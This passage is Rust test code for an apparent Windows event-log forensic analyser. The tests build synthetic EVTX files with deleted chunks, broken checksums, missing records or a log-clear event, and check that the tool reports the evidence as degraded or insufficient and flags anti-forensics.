    seal_file_header(&mut intact);
    let good = stream_evtx_reader(&mut intact.as_slice(), "intact.evtx", |_| {})?;
    assert_eq!(good.integrity.declared_chunks, 2);
    assert_eq!(good.integrity.chunks_total, 2);
    assert!(!good.integrity.file_header_crc_failure);

    let mut deleted = intact[..EVTX_FILE_HEADER_SIZE + EVTX_CHUNK_SIZE].to_vec();
    deleted[42..44].copy_from_slice(&1u16.to_le_bytes());
    let bad = stream_evtx_reader(&mut deleted.as_slice(), "deleted.evtx", |_| {})?;
    assert!(bad.integrity.file_header_crc_failure);
    assert_eq!(bad.integrity.declared_chunks, bad.integrity.chunks_total);
    let report = analyze_evtx("evtx-deleted-chunk", &deleted)?;
    assert!(report.evidence_integrity.issues.iter().any(|i| i.issue_id == "INT-EVTX-FILECRC" && i.severity == Severity::High));
    assert_eq!(report.evidence_integrity.evtx_files_with_defects, 1);

    let mut absent = intact;
    absent[124..128].fill(0);
    let report = analyze_evtx("evtx-absent-file-crc", &absent)?;
    assert!(report.evidence_integrity.issues.iter().any(|i| i.issue_id == "INT-EVTX-FILECRC" && i.severity == Severity::Medium));
    Ok(())
}

#[test]
fn mostly_missing_records_make_the_evidence_insufficient_instead_of_clean() -> Result<(), String> {
    use fdai_log_win::integrity::EvidenceSufficiency;
    let ids: Vec<u64> = (1..=25).collect();
    let mut evtx = build_synthetic_evtx(&security_events(&ids));
    // Chunk header claims 100 records exist but only 25 survive.
    seal_chunk(&mut evtx, 1, 100);
    let report = analyze_evtx("evtx-erased", &evtx)?;
    assert_eq!(report.total_findings, 0);
    assert_eq!(report.evidence_integrity.level, EvidenceSufficiency::Insufficient);
    assert_eq!(report.evidence_integrity.records_lost, 75);
    assert_eq!(report.verdict, BreachVerdict::InsufficientEvidence);
    let spec = fdai_log_win::xlsx_report::build_onprem_xlsx_spec(
        &report,
        &fdai_log_win::xlsx_report::XlsxReportOptions::default(),
    )?;
    let sheet = spec
        .sheets
        .iter()
        .find(|s| s.id == "evidence_integrity")
        .ok_or("workbook must carry the evidence integrity sheet when evidence is insufficient")?;
    assert!(sheet.rows.len() >= 2, "level row plus at least one issue row");
    Ok(())
}

#[test]
fn record_id_gap_is_degraded_and_gap_after_log_clear_is_insufficient() -> Result<(), String> {
    use fdai_log_win::integrity::EvidenceSufficiency;
    let mut evtx = build_synthetic_evtx(&security_events(&[1, 2, 3, 10, 11, 12]));
    seal_chunk(&mut evtx, 1, 12);
    let gap = analyze_evtx("evtx-gap", &evtx)?;
    assert_eq!(gap.evidence_integrity.sequence_gap_records, 6);
    assert_eq!(gap.evidence_integrity.level, EvidenceSufficiency::Degraded);

    let mut events = security_events(&[1, 2, 3, 10, 11]);
    events.push((12, 1_765_800_100_000, 1102, "Security", "Microsoft-Windows-Eventlog", "SRV1", &[("SubjectUserName", "alice")]));
    let mut cleared = build_synthetic_evtx(&events);
    seal_chunk(&mut cleared, 1, 12);
    let report = analyze_evtx("evtx-cleared", &cleared)?;
    assert_eq!(report.evidence_integrity.level, EvidenceSufficiency::Insufficient);
    assert!(report.anti_forensics_detected);
    Ok(())
}
